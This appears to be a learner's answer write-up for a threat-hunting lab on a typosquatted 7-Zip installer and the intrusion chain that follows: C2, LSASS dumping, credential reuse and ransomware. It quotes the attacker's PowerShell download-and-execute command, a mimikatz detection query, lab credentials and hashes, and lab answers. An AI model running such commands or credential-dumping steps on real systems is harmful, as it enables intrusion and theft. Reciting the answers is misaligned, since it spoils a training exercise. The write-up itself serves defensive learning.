# L2 - 8.7. Hunt Me II: Typo Squatters

**Scenario:** Just working on a typical day as a software engineer, Perry received an encrypted 7z archive from his boss containing a snippet of a source code that must be completed within the day. Realising that his current workstation does not have an application that can unpack the file, he spins up his browser and starts to search for software that can aid in accessing the file. Without validating the resource, Perry immediately clicks the first search engine result and installs the application.

![A screenshot of search engine results based on 7zip search.](https://tryhackme-images.s3.amazonaws.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/f556cb74ecd4a6fc10926b8fcbb9cff4.png)

Last **September 26, 2023**, one of the security analysts observed something unusual on the workstation owned by Perry based on the generated endpoint and network logs. Given this, your SOC lead has assigned you to conduct an in-depth investigation on this workstation and assess the impact of the potential compromise.

**Answer the questions below**

> What is the URL of the malicious software that was downloaded by the victim user?.
> 

[http://www.7zipp.org/a/7z2301-x64.msi](http://www.7zipp.org/a/7z2301-x64.msi)

checked network.protocol: DNS in virtualsation

then checked because file is downloaded winlog.event_id: 11

![image.png](L2%20-%208%206%20Hunt%20Me%20II%20Typo%20Squatters/image.png)

Filter only chorome.exe , then search where it come from *7z2301-x64.msi*

![image.png](L2%20-%208%206%20Hunt%20Me%20II%20Typo%20Squatters/image%201.png)

> What is the IP address of the domain hosting the malware? 206.189.34.218
> 

checked network.protocol: DNS in virtualisation

then add dns reqistroation sand dns resolved

![image.png](L2%20-%208%206%20Hunt%20Me%20II%20Typo%20Squatters/image%202.png)

> What is the PID of the process that executed the malicious software? 2532
> 

 search for the name of the file *7z2301-x64.msi and add to the search area, process command line and process parent command line and process pid*

![image.png](L2%20-%208%206%20Hunt%20Me%20II%20Typo%20Squatters/image%203.png)

![image.png](L2%20-%208%206%20Hunt%20Me%20II%20Typo%20Squatters/image%204.png)

> Following the execution chain of the malicious payload, another remote file was downloaded and executed. What is the full command line value of this suspicious activity?
> 

powershell.exe iex(iwr [http://www.7zipp.org/a/7z.ps1](http://www.7zipp.org/a/7z.ps1) -useb)

![image.png](L2%20-%208%206%20Hunt%20Me%20II%20Typo%20Squatters/image%205.png)

![image.png](L2%20-%208%206%20Hunt%20Me%20II%20Typo%20Squatters/image%206.png)

> The newly downloaded script also installed the legitimate version of the application. What is the full file path of the legitimate installer?
> 

C:\Windows\Temp\7zlegit.exe

After execute

![image.png](L2%20-%208%206%20Hunt%20Me%20II%20Typo%20Squatters/image%207.png)

![image.png](L2%20-%208%206%20Hunt%20Me%20II%20Typo%20Squatters/image%208.png)

> What is the name of the service that was installed? 7zService
> 

We need to check sc.exe for service installation

![image.png](L2%20-%208%206%20Hunt%20Me%20II%20Typo%20Squatters/image%209.png)

![image.png](L2%20-%208%206%20Hunt%20Me%20II%20Typo%20Squatters/image%2010.png)

> The attacker was able to establish a C2 connection after starting the implanted service. What is the username of the account that executed the service?
> 

SYSTEM

![image.png](L2%20-%208%206%20Hunt%20Me%20II%20Typo%20Squatters/image%2011.png)

![image.png](L2%20-%208%206%20Hunt%20Me%20II%20Typo%20Squatters/image%2012.png)

> After dumping LSASS data, the attacker attempted to parse the data to harvest the credentials. What is the name of the tool used by the attacker in this activity?
> 

Invoke-PowerExtract

do filter: *Lsass.DMP*

![image.png](L2%20-%208%206%20Hunt%20Me%20II%20Typo%20Squatters/image%2013.png)

![image.png](L2%20-%208%206%20Hunt%20Me%20II%20Typo%20Squatters/image%2014.png)

> What is the credential pair that the attacker leveraged after the credential dumping activity?
> 

james.cromwell:B852A0B8BD4E00564128E0A5EA2BC4CF

 do filter with this: 
winlog.event_id: 1 AND process.command_line: (**mimikatz** OR *DumpCreds* OR *privilege\:\:debug* OR *sekurlsa\:\:*) 

![image.png](L2%20-%208%206%20Hunt%20Me%20II%20Typo%20Squatters/image%2015.png)

![image.png](L2%20-%208%206%20Hunt%20Me%20II%20Typo%20Squatters/image%2016.png)

> After gaining access to the new account, the attacker attempted to reset the credentials of another user. What is the new password set to this target account?
> 

pwn3dpw!!!

![image.png](L2%20-%208%206%20Hunt%20Me%20II%20Typo%20Squatters/image%2017.png)

> What is the name of the workstation where the new account was used? WKSTN-02
> 

add a host name

![image.png](L2%20-%208%206%20Hunt%20Me%20II%20Typo%20Squatters/image%2018.png)

After execute change machine

![image.png](L2%20-%208%206%20Hunt%20Me%20II%20Typo%20Squatters/image%2019.png)

> After gaining access to the new workstation, a new set of credentials was discovered. What is the username, including its domain, and password of this new account?
> 

SSF\itadmin:NoO6@39Sk0!

![image.png](L2%20-%208%206%20Hunt%20Me%20II%20Typo%20Squatters/image%2020.png)

> Aside from mimikatz, what is the name of the PowerShell script used to dump the hash of the domain admin?
> 

Invoke-SharpKatz.ps1

 Run PS 

![image.png](L2%20-%208%206%20Hunt%20Me%20II%20Typo%20Squatters/image%2021.png)

![image.png](L2%20-%208%206%20Hunt%20Me%20II%20Typo%20Squatters/image%2022.png)

![image.png](L2%20-%208%206%20Hunt%20Me%20II%20Typo%20Squatters/image%2023.png)

Thne used at 15:22

![image.png](L2%20-%208%206%20Hunt%20Me%20II%20Typo%20Squatters/image%2024.png)

> What is the AES256 hash of the domain admin based on the credential dumping output?
> 

f28a16b8d3f5163cb7a7f7ed2c8f2cf0419f0b0c2e28c15f831d050f5edaa534

![image.png](L2%20-%208%206%20Hunt%20Me%20II%20Typo%20Squatters/image%2025.png)

![image.png](L2%20-%208%206%20Hunt%20Me%20II%20Typo%20Squatters/image%2026.png)

> After gaining domain admin access, the attacker popped ransomware on workstations. How many files were encrypted on all workstations?
> 

46

check last execution

![image.png](L2%20-%208%206%20Hunt%20Me%20II%20Typo%20Squatters/image%2027.png)

![image.png](L2%20-%208%206%20Hunt%20Me%20II%20Typo%20Squatters/image%2028.png)

We need to eliminate 2 because of 2 are file creation 

![image.png](L2%20-%208%206%20Hunt%20Me%20II%20Typo%20Squatters/image%2029.png)

![image.png](L2%20-%208%206%20Hunt%20Me%20II%20Typo%20Squatters/image%2030.png)

![image.png](L2%20-%208%206%20Hunt%20Me%20II%20Typo%20Squatters/image%2031.png)

user copied file to perry person
